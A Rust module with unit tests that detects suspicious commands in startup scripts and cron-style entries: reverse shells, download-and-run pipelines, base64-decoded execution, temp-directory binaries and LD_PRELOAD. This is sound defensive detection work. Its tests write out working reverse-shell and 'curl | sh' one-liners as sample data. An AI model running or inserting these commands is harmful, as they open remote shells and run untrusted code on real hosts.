//! What is suspicious in a command or a script. The server decides how
//! serious each flag is; see docs/design/autostart-containers.md.

use crate::shell::{base, split, Cmd};
use serde::Serialize;

pub const REVERSE_SHELL: &str = "reverse_shell";
pub const DOWNLOAD_AND_RUN: &str = "download_and_run";
pub const ENCODED_COMMAND: &str = "encoded_command";
pub const RUNS_FROM_TEMP: &str = "runs_from_temp";
pub const PRELOAD: &str = "preload";
pub const HIDDEN_PATH: &str = "hidden_path";
pub const ROOT_RUNS_FROM_HOME: &str = "root_runs_from_home";
pub const WRITABLE_BY_EVERYONE: &str = "writable_by_everyone";
pub const WRITABLE_BY_GROUP: &str = "writable_by_group";
pub const OWNED_BY_OTHER: &str = "owned_by_other";
pub const SUDO_ALL_WITHOUT_PASSWORD: &str = "sudo_all_without_password";
pub const SUDO_COMMAND_WITHOUT_PASSWORD: &str = "sudo_command_without_password";
pub const SUDO_EVERYONE: &str = "sudo_everyone";
pub const SUDO_NEGATED_COMMAND: &str = "sudo_negated_command";
pub const SUDO_NO_AUTHENTICATION: &str = "sudo_no_authentication";

const MAX_LINES: usize = 20;
/// What is looked at in one line.
const MAX_LINE: usize = 64 * 1024;

/// A flag and the lines of the file it was seen in; no lines when it is
/// about all of the entry.
#[derive(Serialize, Clone, Debug, PartialEq)]
pub struct Flag {
    pub flag: &'static str,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub lines: Vec<usize>,
    /// All of the lines, when there are more than are listed.
    #[serde(skip_serializing_if = "is_zero")]
    pub count: usize,
}

fn is_zero(n: &usize) -> bool {
    *n == 0
}

/// add notes a flag, at a line unless that is 0.
pub fn add(flags: &mut Vec<Flag>, flag: &'static str, line: usize) {
    let at = flags.iter().position(|f| f.flag == flag);
    let at = at.unwrap_or_else(|| {
        flags.push(Flag {
            flag,
            lines: Vec::new(),
            count: 0,
        });
        flags.len() - 1
    });
    if line > 0 {
        flags[at].count += 1;
        if flags[at].lines.len() < MAX_LINES {
            flags[at].lines.push(line);
        }
    }
}

const TEMP_DIRS: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/"];
const DOWNLOADERS: &[&str] = &["curl", "wget", "fetch"];
const SCRIPT_LANGUAGES: &[&str] = &["python", "python2", "python3", "perl", "ruby", "php"];
/// Dot directories that programs are commonly installed in.
const USUAL_DOT_DIRS: &[&str] = &[
    ".acme.sh",
    ".asdf",
    ".bun",
    ".cargo",
    ".composer",
    ".conda",
    ".config",
    ".cursor-server",
    ".deno",
    ".dotnet",
    ".fzf",
    ".krew",
    ".linuxbrew",
    ".local",
    ".npm",
    ".npm-global",
    ".nvm",
    ".oh-my-zsh",
    ".poetry",
    ".pyenv",
    ".rbenv",
    ".rvm",
    ".sdkman",
    ".venv",
    ".volta",
    ".vscode-server",
];

/// check_command returns the flags of one command line.
pub fn check_command(line: &str, as_root: bool) -> Vec<&'static str> {
    let cmds = split(collector::text::cut(line, MAX_LINE).0);
    let mut out = check_script_line(line, &cmds);
    let runs = || cmds.iter().flat_map(Cmd::runs);
    if runs().any(is_hidden) {
        out.push(HIDDEN_PATH);
    }
    if as_root && runs().any(|p| p.starts_with("/home/")) {
        out.push(ROOT_RUNS_FROM_HOME);
    }
    out
}

/// check_script adds the flags of a script, with their line numbers. A
/// hidden path is not flagged: startup files are full of them.
pub fn check_script(text: &str, flags: &mut Vec<Flag>) {
    let mut lines = text.lines().enumerate();
    while let Some((i, first)) = lines.next() {
        if first.trim_start().starts_with('#') {
            continue;
        }
        let mut line = first.to_string();
        while line.ends_with('\\') && line.len() < MAX_LINE {
            line.pop();
            match lines.next() {
                Some((_, more)) => line.push_str(more),
                None => break,
            }
        }
        let line = collector::text::cut(&line, MAX_LINE).0;
        for flag in check_script_line(line, &split(line)) {
            add(flags, flag, i + 1);
        }
    }
}

fn check_script_line(line: &str, cmds: &[Cmd]) -> Vec<&'static str> {
    let mut out = Vec::new();
    let mut check = |flag, seen: bool| {
        if seen {
            out.push(flag);
        }
    };
    check(REVERSE_SHELL, is_reverse_shell(line, cmds));
    let download = |c: &Cmd| c.is(DOWNLOADERS);
    let kept_and_run = || {
        cmds.iter().any(download) && cmds.iter().any(|c| c.is(&["chmod"]) && makes_executable(c))
    };
    check(
        DOWNLOAD_AND_RUN,
        output_is_run(cmds, download) || kept_and_run(),
    );
    check(
        ENCODED_COMMAND,
        output_is_run(cmds, decodes) || python_decodes(line, cmds),
    );
    let temp = |p: &str| TEMP_DIRS.iter().any(|d| p.starts_with(d));
    check(RUNS_FROM_TEMP, cmds.iter().flat_map(Cmd::runs).any(temp));
    check(PRELOAD, sets_preload(line));
    out
}

pub fn sets_preload(line: &str) -> bool {
    ["LD_PRELOAD=", "LD_AUDIT="].iter().any(|name| {
        let value = line
            .split_once(name)
            .map(|(_, v)| v.trim_start_matches(['"', '\'']));
        value.is_some_and(|v| v.starts_with(|c: char| !c.is_whitespace() && c != ';'))
    })
}

fn makes_executable(chmod: &Cmd) -> bool {
    let octal =
        |w: &String| w.len() >= 3 && w.chars().all(|c| c.is_ascii_digit()) && w.contains('7');
    chmod.words.iter().any(|w| w.contains("+x") || octal(w))
}

/// output_is_run says whether a command that `from` picks is piped into an
/// interpreter or stands in the arguments of one.
fn output_is_run(cmds: &[Cmd], from: impl Fn(&Cmd) -> bool) -> bool {
    cmds.iter().any(|c| {
        let mut source = c.piped_from;
        while let Some(s) = source.filter(|_| c.runs_its_input()) {
            if from(&cmds[s]) {
                return true;
            }
            source = cmds[s].piped_from;
        }
        from(c) && c.inside.is_some_and(|o| cmds[o].runs_its_arguments())
    }) || cmds.iter().any(|c| {
        // eval "$(echo ... | base64 -d)": the last command of the pipe is inside.
        c.inside.is_some_and(|o| cmds[o].runs_its_arguments())
            && c.piped_from.is_some_and(|s| from(&cmds[s]))
    })
}

fn decodes(c: &Cmd) -> bool {
    let has = |names: &[&str]| c.words.iter().any(|w| names.contains(&w.as_str()));
    (c.is(&["base64", "base32"]) && has(&["-d", "-D", "--decode", "-di"]))
        || (c.is(&["xxd"]) && c.words.iter().any(|w| w.starts_with("-r")))
        || (c.is(&["openssl"]) && has(&["-d"]))
}

fn python_decodes(line: &str, cmds: &[Cmd]) -> bool {
    cmds.iter().any(|c| c.is(SCRIPT_LANGUAGES))
        && ["b64decode", "decode_base64", "base64_decode"]
            .iter()
            .any(|f| line.contains(f))
        && ["exec", "eval", "system"].iter().any(|f| line.contains(f))
}

fn is_reverse_shell(line: &str, cmds: &[Cmd]) -> bool {
    if ["/dev/tcp/", "/dev/udp/"].iter().any(|d| line.contains(d)) {
        return true;
    }
    let netcat = |c: &Cmd| c.is(&["nc", "ncat", "netcat", "nc.traditional", "nc.openbsd"]);
    let executes = |w: &String| {
        ["-c", "--exec", "--sh-exec"].contains(&w.as_str())
            || (w.starts_with('-') && !w.starts_with("--") && w.contains('e'))
    };
    let socat_runs = |w: &String| {
        let w = w.to_ascii_lowercase();
        w.starts_with("exec:") || w.starts_with("system:")
    };
    let script = || {
        line.contains("socket")
            && ["dup2", "/bin/sh", "/bin/bash", "pty.spawn"]
                .iter()
                .any(|f| line.contains(f))
    };
    cmds.iter().any(|c| {
        (netcat(c) && c.words.iter().any(executes))
            || (c.is(&["socat"]) && c.words.iter().any(socat_runs))
            || (c.is(SCRIPT_LANGUAGES) && script())
    }) || (cmds.iter().any(netcat) && cmds.iter().any(|c| c.is(&["mkfifo", "mknod"])))
        || output_is_run(cmds, netcat)
}

fn is_hidden(path: &str) -> bool {
    let hidden = |part: &str| {
        part.len() > 1 && part.starts_with('.') && part != ".." && !USUAL_DOT_DIRS.contains(&part)
    };
    // A bare ".x" is not a path.
    path.contains('/') && base(path) != "." && path.split('/').any(hidden)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn flags(line: &str) -> Vec<&'static str> {
        check_command(line, true)
    }

    #[test]
    fn suspicious_commands() {
        for (line, want) in [
            ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", REVERSE_SHELL),
            ("nc -e /bin/sh 10.0.0.1 4444", REVERSE_SHELL),
            ("/usr/bin/ncat --sh-exec /bin/sh h 1", REVERSE_SHELL),
            (
                "rm /run/f; mkfifo /run/f; cat /run/f | sh -i 2>&1 | nc h 1 > /run/f",
                REVERSE_SHELL,
            ),
            ("socat TCP:h:1 EXEC:/bin/sh,pty", REVERSE_SHELL),
            ("nc h 1 | sh", REVERSE_SHELL),
            (
                "python3 -c 'import socket,os;s=socket.socket();os.dup2(s.fileno(),0)'",
                REVERSE_SHELL,
            ),
            ("curl -fsSL https://x/a.sh | sh", DOWNLOAD_AND_RUN),
            (
                "wget -qO- https://x/a | sudo -E bash -s -- --yes",
                DOWNLOAD_AND_RUN,
            ),
            ("curl x | tee /var/log/a | bash -", DOWNLOAD_AND_RUN),
            ("curl x | python3", DOWNLOAD_AND_RUN),
            ("bash -c \"$(curl -fsSL https://x)\"", DOWNLOAD_AND_RUN),
            ("bash <(curl -s https://x)", DOWNLOAD_AND_RUN),
            ("eval `wget -qO- x`", DOWNLOAD_AND_RUN),
            ("sh -c 'curl x | sh'", DOWNLOAD_AND_RUN),
            (
                "curl -o /opt/a x && chmod +x /opt/a && /opt/a",
                DOWNLOAD_AND_RUN,
            ),
            ("echo aGkK | base64 -d | sh", ENCODED_COMMAND),
            ("eval \"$(echo aGkK | base64 --decode)\"", ENCODED_COMMAND),
            (
                "python3 -c \"exec(__import__('base64').b64decode('eA=='))\"",
                ENCODED_COMMAND,
            ),
            ("/tmp/x --daemon", RUNS_FROM_TEMP),
            ("cd / && nohup /dev/shm/.a &", RUNS_FROM_TEMP),
            ("sh /var/tmp/x.sh", RUNS_FROM_TEMP),
            ("A=1 nice -n 19 /tmp/x", RUNS_FROM_TEMP),
            ("LD_PRELOAD=/usr/lib/x.so /usr/bin/a", PRELOAD),
            ("/usr/lib/.cache/x", HIDDEN_PATH),
            ("bash -c /opt/.x/run", HIDDEN_PATH),
            ("/home/ann/backup.sh", ROOT_RUNS_FROM_HOME),
            ("python3 /home/ann/a.py", ROOT_RUNS_FROM_HOME),
        ] {
            assert!(flags(line).contains(&want), "{line}: {:?}", flags(line));
        }
    }

    #[test]
    fn ordinary_commands() {
        for line in [
            "",
            "cd / && run-parts --report /etc/cron.hourly",
            "find /tmp/ -mtime +7 -delete",
            "rm -rf /tmp/x > /dev/null 2>&1",
            "curl -fsS https://hc/ping > /dev/null",
            "curl -s https://x | jq .a",
            "curl -s https://x | python3 -m json.tool",
            "curl -s x | python3 -c 'import sys'",
            "X=$(curl -s x); echo $X",
            "nc -zv db 5432",
            "nc -z -w 1 h 1 || echo down | mail root",
            "echo aGk= | base64 -d > /etc/x",
            "tar czf - /srv | base64 | mail root",
            "openssl x509 -in a | sh -c 'cat'",
            "/root/.acme.sh/acme.sh --cron --home /root/.acme.sh",
            "/root/.local/bin/job",
            "[ -x /usr/sbin/anacron ] || ( cd / && run-parts /etc/cron.daily )",
            "test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r",
            "LD_PRELOAD= /usr/bin/a",
            "cat /home/ann/x",
        ] {
            assert_eq!(flags(line), Vec::<&str>::new(), "{line}");
        }
        assert!(check_command("/home/ann/backup.sh", false).is_empty());
    }

    #[test]
    fn scripts_give_line_numbers() {
        let mut got = Vec::new();
        let text = "#!/bin/sh\n# curl x | sh\nexport A=1\ncurl x \\\n | sh\n. ~/.x/env\n/tmp/a\ncurl y | sh\n";
        check_script(text, &mut got);
        let flag = |flag, lines: &[usize]| Flag {
            flag,
            lines: lines.to_vec(),
            count: lines.len(),
        };
        assert_eq!(
            got,
            [flag(DOWNLOAD_AND_RUN, &[4, 8]), flag(RUNS_FROM_TEMP, &[7])]
        );
        let mut many = Vec::new();
        check_script(&"/tmp/a\n".repeat(30), &mut many);
        assert_eq!((many[0].lines.len(), many[0].count), (20, 30));
    }

    /// Whatever is in a file, nothing panics.
    #[test]
    fn odd_text() {
        for line in [
            "\\", "$(", ")", "`", "|", "| sh", "&", ">(", "a$(b)c)d", "é\\", "eval", "sh -c",
            "sudo -u",
        ] {
            check_command(line, true);
        }
    }
}
